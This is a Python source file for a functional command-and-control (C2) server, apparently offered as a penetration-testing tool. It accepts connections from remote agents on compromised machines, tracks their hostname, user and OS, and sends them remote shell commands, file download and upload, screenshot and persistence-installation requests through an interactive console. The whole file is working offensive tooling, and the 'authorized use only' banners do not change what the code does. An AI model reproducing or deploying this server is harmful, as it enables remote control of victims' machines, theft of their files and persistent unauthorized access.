#!/usr/bin/env python3
"""
C2 Server - Command and Control Server
FOR AUTHORIZED PENETRATION TESTING ONLY

Usage: python c2_server.py [--port 8080]
"""
import socket
import threading
import json
import base64
import os
import sys
from datetime import datetime

class C2Server:
    def __init__(self, host='0.0.0.0', port=8080):
        self.host = host
        self.port = port
        self.agents = {}  # {agent_id: {'socket': s, 'info': {}}}
        self.current_agent = None
        self.running = True
        
    def log(self, msg, level="INFO"):
        timestamp = datetime.now().strftime("%H:%M:%S")
        colors = {
            "INFO": "\033[94m",
            "SUCCESS": "\033[92m",
            "WARNING": "\033[93m",
            "ERROR": "\033[91m",
            "RESET": "\033[0m"
        }
        print(f"{colors.get(level, '')}{timestamp} [{level}]{colors['RESET']} {msg}")

    def start(self):
        """Start the C2 server"""
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.bind((self.host, self.port))
        self.server.listen(5)
        
        self.log(f"C2 Server listening on {self.host}:{self.port}", "SUCCESS")
        self.log("Waiting for agents to connect...", "INFO")
        
        # Start listener thread
        listener = threading.Thread(target=self.accept_connections, daemon=True)
        listener.start()
        
        # Start command interface
        self.command_interface()

    def accept_connections(self):
        """Accept incoming agent connections"""
        while self.running:
            try:
                client_socket, addr = self.server.accept()
                agent_id = f"{addr[0]}:{addr[1]}"
                
                # Get agent info
                try:
                    info_data = client_socket.recv(4096).decode()
                    agent_info = json.loads(info_data)
                except:
                    agent_info = {"hostname": "unknown", "user": "unknown", "os": "unknown"}
                
                self.agents[agent_id] = {
                    'socket': client_socket,
                    'info': agent_info,
                    'connected': datetime.now()
                }
                
                self.log(f"New agent connected: {agent_id} ({agent_info.get('hostname', 'unknown')})", "SUCCESS")
                
            except Exception as e:
                if self.running:
                    self.log(f"Connection error: {e}", "ERROR")

    def send_command(self, agent_id, command):
        """Send command to agent and get response"""
        if agent_id not in self.agents:
            self.log("Agent not found", "ERROR")
            return None
            
        try:
            sock = self.agents[agent_id]['socket']
            sock.send(command.encode())
            
            # Receive response
            response = b""
            sock.settimeout(30)
            while True:
                try:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                    if len(chunk) < 4096:
                        break
                except socket.timeout:
                    break
                    
            return response.decode(errors='replace')
            
        except Exception as e:
            self.log(f"Command failed: {e}", "ERROR")
            # Remove dead agent
            del self.agents[agent_id]
            if self.current_agent == agent_id:
                self.current_agent = None
            return None

    def print_banner(self):
        banner = """
\033[91m╔═══════════════════════════════════════════════════════════╗
║   ██████╗██████╗     ███████╗██████╗  █████╗ ███╗   ███╗  ║
║  ██╔════╝╚════██╗    ██╔════╝██╔══██╗██╔══██╗████╗ ████║  ║
║  ██║      █████╔╝    █████╗  ██████╔╝███████║██╔████╔██║  ║
║  ██║     ██╔═══╝     ██╔══╝  ██╔══██╗██╔══██║██║╚██╔╝██║  ║
║  ╚██████╗███████╗    ██║     ██║  ██║██║  ██║██║ ╚═╝ ██║  ║
║   ╚═════╝╚══════╝    ╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═╝  ║
╠═══════════════════════════════════════════════════════════╣
║  \033[93mFOR AUTHORIZED PENETRATION TESTING ONLY\033[91m                   ║
╚═══════════════════════════════════════════════════════════╝\033[0m
"""
        print(banner)

    def print_help(self):
        help_text = """
\033[96m╔═══════════════════════════════════════════════════════════╗
║                     AVAILABLE COMMANDS                     ║
╠═══════════════════════════════════════════════════════════╣
║  \033[93mSESSION MANAGEMENT:\033[96m                                      ║
║    agents / list      - List all connected agents          ║
║    use <id>           - Select agent to interact with      ║
║    kill <id>          - Disconnect an agent                ║
║    back               - Deselect current agent             ║
╠═══════════════════════════════════════════════════════════╣
║  \033[93mAGENT COMMANDS (requires selected agent):\033[96m                ║
║    shell <cmd>        - Execute shell command              ║
║    download <path>    - Download file from agent           ║
║    upload <src> <dst> - Upload file to agent               ║
║    sysinfo            - Get system information             ║
║    pwd                - Print working directory            ║
║    cd <path>          - Change directory                   ║
║    ls / dir           - List directory contents            ║
║    ps                 - List running processes             ║
║    screenshot         - Take screenshot (if supported)     ║
║    persist            - Install persistence (careful!)     ║
╠═══════════════════════════════════════════════════════════╣
║  \033[93mOTHER:\033[96m                                                   ║
║    help               - Show this help menu                ║
║    clear              - Clear screen                       ║
║    exit               - Shutdown C2 server                 ║
╚═══════════════════════════════════════════════════════════╝\033[0m
"""
        print(help_text)

    def list_agents(self):
        if not self.agents:
            self.log("No agents connected", "WARNING")
            return
            
        print("\n\033[96m╔════╦═══════════════════════╦════════════════╦═════════════╦══════════════╗")
        print("║ ID ║ Address               ║ Hostname       ║ User        ║ OS           ║")
        print("╠════╬═══════════════════════╬════════════════╬═════════════╬══════════════╣")
        
        for i, (agent_id, data) in enumerate(self.agents.items()):
            info = data['info']
            marker = "→" if agent_id == self.current_agent else " "
            print(f"║{marker}{i:<3}║ {agent_id:<21} ║ {info.get('hostname', 'N/A'):<14} ║ {info.get('user', 'N/A'):<11} ║ {info.get('os', 'N/A'):<12} ║")
        
        print("╚════╩═══════════════════════╩════════════════╩═════════════╩══════════════╝\033[0m\n")

    def command_interface(self):
        """Interactive command interface"""
        self.print_banner()
        self.print_help()
        
        while self.running:
            try:
                # Build prompt
                if self.current_agent:
                    info = self.agents.get(self.current_agent, {}).get('info', {})
                    hostname = info.get('hostname', 'agent')
                    prompt = f"\033[91mC2\033[0m(\033[92m{hostname}\033[0m)> "
                else:
                    prompt = "\033[91mC2\033[0m> "
                
                cmd = input(prompt).strip()
                
                if not cmd:
                    continue
                    
                parts = cmd.split()
                action = parts[0].lower()
                args = parts[1:] if len(parts) > 1 else []
                
                # Session management commands
                if action in ['agents', 'list', 'sessions']:
                    self.list_agents()
                    
                elif action == 'use':
                    if not args:
                        self.log("Usage: use <agent_id or index>", "WARNING")
                        continue
                    
                    target = args[0]
                    # Try by index
                    try:
                        idx = int(target)
                        agent_ids = list(self.agents.keys())
                        if 0 <= idx < len(agent_ids):
                            self.current_agent = agent_ids[idx]
                            self.log(f"Selected agent: {self.current_agent}", "SUCCESS")
                        else:
                            self.log("Invalid agent index", "ERROR")
                    except ValueError:
                        # Try by ID
                        if target in self.agents:
                            self.current_agent = target
                            self.log(f"Selected agent: {self.current_agent}", "SUCCESS")
                        else:
                            self.log("Agent not found", "ERROR")
                            
                elif action == 'back':
                    self.current_agent = None
                    self.log("Deselected agent", "INFO")
                    
                elif action == 'kill':
                    if not args:
                        self.log("Usage: kill <agent_id or index>", "WARNING")
                        continue
                    target = args[0]
                    try:
                        idx = int(target)
                        agent_ids = list(self.agents.keys())
                        if 0 <= idx < len(agent_ids):
                            target = agent_ids[idx]
                    except ValueError:
                        pass
                    
                    if target in self.agents:
                        self.agents[target]['socket'].close()
                        del self.agents[target]
                        if self.current_agent == target:
                            self.current_agent = None
                        self.log(f"Killed agent: {target}", "SUCCESS")
                    else:
                        self.log("Agent not found", "ERROR")
                        
                elif action == 'help':
                    self.print_help()
                    
                elif action == 'clear':
                    os.system('cls' if os.name == 'nt' else 'clear')
                    self.print_banner()
                    
                elif action == 'exit':
                    self.log("Shutting down C2 server...", "WARNING")
                    self.running = False
                    for agent_id, data in self.agents.items():
                        data['socket'].close()
                    self.server.close()
                    break
                    
                # Agent commands (require selected agent)
                elif action in ['shell', 'download', 'upload', 'sysinfo', 'pwd', 'cd', 'ls', 'dir', 'ps', 'screenshot', 'persist']:
                    if not self.current_agent:
                        self.log("No agent selected. Use 'use <id>' first.", "WARNING")
                        continue
                    
                    # Build command for agent
                    agent_cmd = json.dumps({
                        'action': action,
                        'args': args
                    })
                    
                    response = self.send_command(self.current_agent, agent_cmd)
                    
                    if response:
                        print(f"\n{response}\n")
                    else:
                        self.log("No response or agent disconnected", "ERROR")
                        
                else:
                    # If agent selected, treat as shell command
                    if self.current_agent:
                        agent_cmd = json.dumps({
                            'action': 'shell',
                            'args': [cmd]
                        })
                        response = self.send_command(self.current_agent, agent_cmd)
                        if response:
                            print(f"\n{response}\n")
                    else:
                        self.log(f"Unknown command: {action}. Type 'help' for commands.", "WARNING")
                        
            except KeyboardInterrupt:
                print()
                self.log("Use 'exit' to quit", "WARNING")
            except Exception as e:
                self.log(f"Error: {e}", "ERROR")

def main():
    import argparse
    parser = argparse.ArgumentParser(description="C2 Server - FOR AUTHORIZED USE ONLY")
    parser.add_argument('--host', default='0.0.0.0', help='Listen host (default: 0.0.0.0)')
    parser.add_argument('--port', type=int, default=8080, help='Listen port (default: 8080)')
    
    args = parser.parse_args()
    
    print("\033[93m[!] WARNING: This tool is for AUTHORIZED penetration testing only!")
    print("[!] Unauthorized access to computer systems is a federal crime.\033[0m\n")
    
    server = C2Server(args.host, args.port)
    server.start()

if __name__ == "__main__":
    main()
